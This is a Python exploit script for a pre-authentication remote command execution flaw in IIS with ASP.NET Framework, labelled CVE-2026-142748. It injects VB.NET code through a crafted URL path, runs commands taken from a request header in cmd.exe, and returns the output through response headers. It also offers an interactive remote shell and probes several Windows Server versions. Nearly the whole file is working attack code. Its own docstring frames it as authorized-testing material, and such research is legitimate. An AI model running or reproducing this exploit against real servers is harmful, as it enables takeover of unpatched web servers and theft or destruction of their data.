#!/usr/bin/env python3
"""iis2shell: CVE-2026-142748 (NemesIIS), pre-auth remote command execution in IIS + ASP.NET Framework.

Usage:
    python3 iis2shell.py http://TARGET
    python3 iis2shell.py http://TARGET --cmd whoami
    python3 iis2shell.py http://TARGET --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515

If the application lives under a path (/app), pass that path in the target URL.

The command travels raw in the X-C0 request header, runs in a fresh cmd.exe inside the IIS worker
process and comes back in the response headers X-O (base64), X-X (exit code) and X-D (how much was
cut). Every request injects a new variation of the payload, because the compiled page initializer
runs once per URL. Python 3 standard library only.

For authorized penetration testing and research on systems you own or have written permission to
test. The vulnerability was patched by Microsoft on 2026-12-08.
"""

import argparse
import base64
import http.client
import os
import re
import ssl
import sys
import time
import urllib.parse

DOTS = 8            # "..." segments between the payload and the target: climb 8 levels from the payload directory
SEG_MAX = 240       # a directory name in the path accepts up to 254 characters; the colon and the nonce take the rest
OUT_MAX = 40000

WIN_SXS_CANDIDATES = [
    # Windows Server 2025 (.NET 4.8.1, 25H2): the directory from the original writeup
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Windows Server 2016 and 2019
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    # Windows Server 2022
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
]

LQ, RQ, NL = "\u201c", "\u201d", "\u2028"   # curly quotes and line separator, accepted by the VB.NET compiler


def vb_lines(nonce):
    """VB.NET source injected into the page. Assumes a page with no Language directive (defaults to VB).

    The injection point is the #ExternalSource pragma inside __BuildControlTree. The payload closes
    that Sub, defines Shared Sub New (runs when the page is instantiated, before ASP.NET throws) and
    opens another Sub for the original End Sub to close. The source arrives through a directory name
    in the physical path, so it cannot contain <, >, |, ", *, ?, : or slashes: the .NET Framework
    rejects legacy paths with those characters and the file stops existing.
    """
    return [
        RQ + ",1)",                                     # closes the #ExternalSource string and completes the directive
        "#If P=0",                                      # only active on the first occurrence of the file name
        "End Sub",
        "Shared Sub New",
        "Dim c=HttpContext.Current",
        "Dim i As New Diagnostics.ProcessStartInfo(" + LQ + "cmd.exe" + RQ + ",Chr(47)&" + LQ + "c " + RQ + "&c.Request.Headers(" + LQ + "X-C0" + RQ + "))",
        "i.UseShellExecute=False",
        "i.RedirectStandardOutput=True",
        "i.RedirectStandardError=True",
        "Dim p=Diagnostics.Process.Start(i)",
        "Dim t=p.StandardError.ReadToEndAsync()",
        "Dim o=p.StandardOutput.ReadToEnd()&t.Result",
        "p.WaitForExit()",
        "Dim b=Convert.ToBase64String(Text.Encoding.UTF8.GetBytes(o))",
        "c.Response.AddHeader(" + LQ + "X-D" + RQ + ",Math.Max(0,b.Length-" + str(OUT_MAX) + ").ToString())",
        "c.Response.AddHeader(" + LQ + "X-X" + RQ + ",p.ExitCode.ToString())",
        "c.Response.AddHeader(" + LQ + "X-O" + RQ + ",b.Substring(0,Math.Min(b.Length," + str(OUT_MAX) + ")))",
        "c.Response.End()",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#End If",
        "'" + nonce + "'",
    ]


def head_segments(lines):
    """Splits the source into directories of at most SEG_MAX characters.

    In the generated code the directories are separated by a backslash, so every chunk ends with an
    empty comment and the next one starts with a line separator: the backslash lands inside the comment.
    """
    segments, cur = [], ""
    for idx, line in enumerate(lines):
        first_of_segment = cur == ""
        piece = ("" if first_of_segment else NL) + line
        if cur and len(cur) + len(piece) + 1 > SEG_MAX:
            segments.append(cur + "'")
            cur = NL + line
        else:
            cur += piece
    segments.append(cur)
    return segments


def exploit_path(winsxs, nonce, dots=None, base=""):
    """base is the application path on the site, for example "/app" when it runs inside another site."""
    segments = head_segments(vb_lines(nonce))
    # the "..." must climb from the last payload chunk to the drive root: inetpub, wwwroot and each chunk
    if dots is None:
        dots = max(DOTS, 2 + len(segments) + 3)
    k = len(segments) + dots + 5          # payload + "..." + Windows + WinSxS + directory + default.aspx + the "?" of the path info
    enc = "/".join(urllib.parse.quote(":" + s if i == 0 else s, safe="(),'=:._+")
                   for i, s in enumerate(segments))
    return ("/(X(A))" + base + "/" + enc + "/..." * dots + "/Windows/WinSxS/" + winsxs
            + "/default.aspx/" + "s" * (3 * k) + "/..?" + "\\.." * k + "?x")


def encode_cmd(cmd):
    """The command travels raw in the X-C0 header: cmd.exe receives exactly this text after /c."""
    if any(ch in cmd for ch in "\r\n") or not all(ord(ch) < 128 and ord(ch) > 32 or ch == " " for ch in cmd):
        raise ValueError("the command must be one ASCII line with no control characters")
    return cmd


def decode_out(b64):
    try:
        return base64.b64decode(b64).decode("utf-8", "replace")
    except Exception:
        return ""


class Client:
    def __init__(self, target, insecure, timeout):
        u = urllib.parse.urlsplit(target if "://" in target else "http://" + target)
        self.tls = u.scheme == "https"
        self.host = u.hostname
        self.port = u.port or (443 if self.tls else 80)
        self.insecure = insecure
        self.timeout = timeout
        self.base = u.path.rstrip("/")

    def get(self, path, cmd):
        if self.tls:
            ctx = ssl._create_unverified_context() if self.insecure else None
            conn = http.client.HTTPSConnection(self.host, self.port, timeout=self.timeout, context=ctx)
        else:
            conn = http.client.HTTPConnection(self.host, self.port, timeout=self.timeout)
        try:
            conn.request("GET", path, headers={"Host": self.host, "X-C0": encode_cmd(cmd), "Connection": "close"})
            resp = conn.getresponse()
            body = resp.read()
            return resp.status, {k.lower(): v for k, v in resp.getheaders()}, body
        finally:
            conn.close()


def run(client, winsxs, cmd, nonce, dots=DOTS):
    path = exploit_path(winsxs, nonce, dots, client.base)
    status, headers, body = client.get(path, cmd)
    if "x-x" not in headers:
        return None, None, status, body
    out = decode_out(headers.get("x-o", ""))
    dropped = headers.get("x-d", "0")
    if dropped.isdigit() and int(dropped) > 0:
        out += "\n[output truncated, %s base64 characters dropped]" % dropped
    return out, headers.get("x-x"), status, body


def main():
    ap = argparse.ArgumentParser(description="Command execution through CVE-2026-142748 (IIS + ASP.NET Framework)")
    ap.add_argument("target", help="http://host or https://host; if the app runs under /app, pass http://host/app")
    ap.add_argument("--winsxs", help="name of the x86_netfx4-aspnet_webadmin_* directory on the target")
    ap.add_argument("--cmd", help="run one command and exit, instead of the interactive prompt")
    ap.add_argument("--timeout", type=int, default=120, help="seconds per request (default 120)")
    ap.add_argument("-k", "--insecure", action="store_true", help="accept an invalid TLS certificate")
    ap.add_argument("-v", "--verbose", action="store_true", help="show the status of every attempt")
    args = ap.parse_args()

    client = Client(args.target, args.insecure, args.timeout)
    candidates = [args.winsxs] if args.winsxs else WIN_SXS_CANDIDATES
    counter = [0]

    def nonce():
        counter[0] += 1
        return "k%d%d" % (int(time.time() * 1000) % 100000000, counter[0])

    ok = False
    dots = max(DOTS, 2 + len(head_segments(vb_lines("x"))) + 3)
    for w in candidates:
        # the number of "..." depends on how deep the site root is; try three margins
        for extra in (0, 4, 8):
            tag = w if args.winsxs else "candidate %d" % (candidates.index(w) + 1)
            try:
                path = exploit_path(w, nonce(), dots + extra, client.base)
                status, headers, body = client.get(path, "echo NEMESIS_OK")
                headers = {k.lower(): v for k, v in headers.items()}
                if "x-x" in headers:
                    ok = True
                    winsxs, dots = w, dots + extra
                    print("[+] RCE confirmado via %s: %s" % (w, decode_out(headers.get("x-o", "")).strip()))
                    break
                if args.verbose:
                    title = re.search(r"<title>([^<]*)", body.decode("utf-8", "replace"))
                    print("[-] %s, margin %d: HTTP %s %s" % (tag, extra, status, title.group(1)[:60] if title else ""))
            except Exception as e:
                if args.verbose:
                    print("[-] %s, margin %d: %s" % (tag, extra, e))
        if ok:
            break
    if not ok:
        print("[!] The target did not respond to the exploit. Check that it is ASP.NET Framework"
              " (X-AspNet-Version: 4.0.30319), that the 2026-12-08 update is not installed, that the application"
              " runs with debug off in web.config, and pass the WinSxS directory with --winsxs.")
        return 1

    if args.cmd is not None:
        out, code, status, body = run(client, winsxs, args.cmd, nonce(), dots)
        if out is None:
            print("[!] No output from the exploit (HTTP %s)." % status)
            return 1
        sys.stdout.write(out)
        if out and not out.endswith("\n"):
            print()
        return 0 if code == "0" else 1

    print("[*] Command shell in the IIS worker process. Each command runs in a fresh cmd.exe; exit quits.")
    while True:
        try:
            cmd = input("nemesiis> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            return 0
        if not cmd:
            continue
        if cmd.lower() in ("exit", "quit"):
            return 0
        try:
            out, code, status, body = run(client, winsxs, cmd, nonce(), dots)
        except Exception as e:
            print("[!] error: %s" % e)
            continue
        if out is None:
            print("[!] no output from the exploit (HTTP %s)" % status)
            continue
        sys.stdout.write(out)
        if out and not out.endswith("\n"):
            print()
        if code != "0":
            print("[exit %s]" % code)


if __name__ == "__main__":
    sys.exit(main())
